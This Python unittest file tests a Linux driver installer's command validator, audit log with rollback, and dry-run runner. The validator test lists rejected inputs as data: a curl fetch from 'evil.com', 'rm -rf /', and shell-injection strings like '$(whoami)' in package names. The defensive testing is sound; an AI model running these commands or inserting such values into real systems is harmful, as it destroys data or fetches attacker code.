"""Unit tests for security auditor, command runner, and audit manager."""

from __future__ import annotations
import tempfile
import unittest
from pathlib import Path

from driverfkw.core.audit import AuditManager
from driverfkw.core.runner import CommandRunner
from driverfkw.core.security import SecurityAuditor
from driverfkw.distro.apt import AptPackageManager
from driverfkw.models.recommendation import ActionType, InstallAction


class TestSecurityAndRunner(unittest.TestCase):

    def test_security_auditor_validation(self):
        # Valid commands
        self.assertTrue(SecurityAuditor.validate_command(["apt-get", "install", "-y", "intel-microcode"]))
        self.assertTrue(SecurityAuditor.validate_command(["dnf", "install", "-y", "akmod-nvidia"]))
        self.assertTrue(SecurityAuditor.validate_command(["pkexec", "pacman", "-S", "--noconfirm", "nvidia-dkms"]))
        self.assertTrue(SecurityAuditor.validate_command(["fwupdmgr", "update", "-y"]))

        # Block unauthorized binary
        self.assertFalse(SecurityAuditor.validate_command(["curl", "http://evil.com/sh"]))
        self.assertFalse(SecurityAuditor.validate_command(["rm", "-rf", "/"]))

        # Block shell injection in arguments
        self.assertFalse(SecurityAuditor.validate_command(["apt-get", "install", "-y", "package;rm -rf /"]))
        self.assertFalse(SecurityAuditor.validate_command(["apt-get", "install", "-y", "foo && bar"]))
        self.assertFalse(SecurityAuditor.validate_command(["apt-get", "install", "-y", "`reboot`"]))
        self.assertFalse(SecurityAuditor.validate_command(["apt-get", "install", "-y", "$(whoami)"]))

    def test_audit_installation_warnings(self):
        warnings = SecurityAuditor.audit_installation(
            packages=["nvidia-driver-550"],
            requires_dkms=True,
            target_driver="nvidia",
            current_driver="nouveau",
        )
        # Should include nouveau conflict warning
        self.assertTrue(any("nouveau" in w for w in warnings))

    def test_audit_manager_and_rollback(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            log_file = Path(tmpdir) / "audit.jsonl"
            audit = AuditManager(log_path=log_file)

            tx = audit.record(
                device_id="pci:0000:01:00.0",
                title="Instalar driver NVIDIA",
                action_type=ActionType.INSTALL_PACKAGES.value,
                packages_installed=["nvidia-driver-550", "nvidia-utils-550"],
                commands_executed=[["apt-get", "install", "-y", "nvidia-driver-550"]],
                status="completed",
            )

            history = audit.get_history()
            self.assertEqual(len(history), 1)
            self.assertEqual(history[0].id, tx.id)
            self.assertEqual(history[0].packages_installed, ["nvidia-driver-550", "nvidia-utils-550"])

            # Test rollback action creation
            apt = AptPackageManager()
            rollback_action = audit.build_rollback_action(tx.id, apt)
            self.assertIsNotNone(rollback_action)
            self.assertEqual(rollback_action.action_type, ActionType.REMOVE_PACKAGES)
            self.assertIn("nvidia-driver-550", rollback_action.commands[0])
            self.assertIn("remove", rollback_action.commands[0])

    def test_command_runner_dry_run(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            log_file = Path(tmpdir) / "audit_dry.jsonl"
            audit = AuditManager(log_path=log_file)
            runner = CommandRunner(dry_run=True, audit_manager=audit)

            output_lines = []
            action = InstallAction(
                action_type=ActionType.INSTALL_PACKAGES,
                title="Prueba de simulación",
                description="Simulando instalación segura",
                commands=[["apt-get", "install", "-y", "--no-install-recommends", "intel-microcode"]],
                packages=["intel-microcode"],
                requires_root=True,
            )

            success = runner.execute_action(action, output_callback=output_lines.append)
            self.assertTrue(success)
            self.assertTrue(any("MODO SIMULACIÓN" in line for line in output_lines))
            self.assertTrue(any("intel-microcode" in line for line in output_lines))

            # Audit log should show simulated transaction
            history = audit.get_history()
            self.assertEqual(len(history), 1)
            self.assertEqual(history[0].status, "simulated")


if __name__ == "__main__":
    unittest.main()
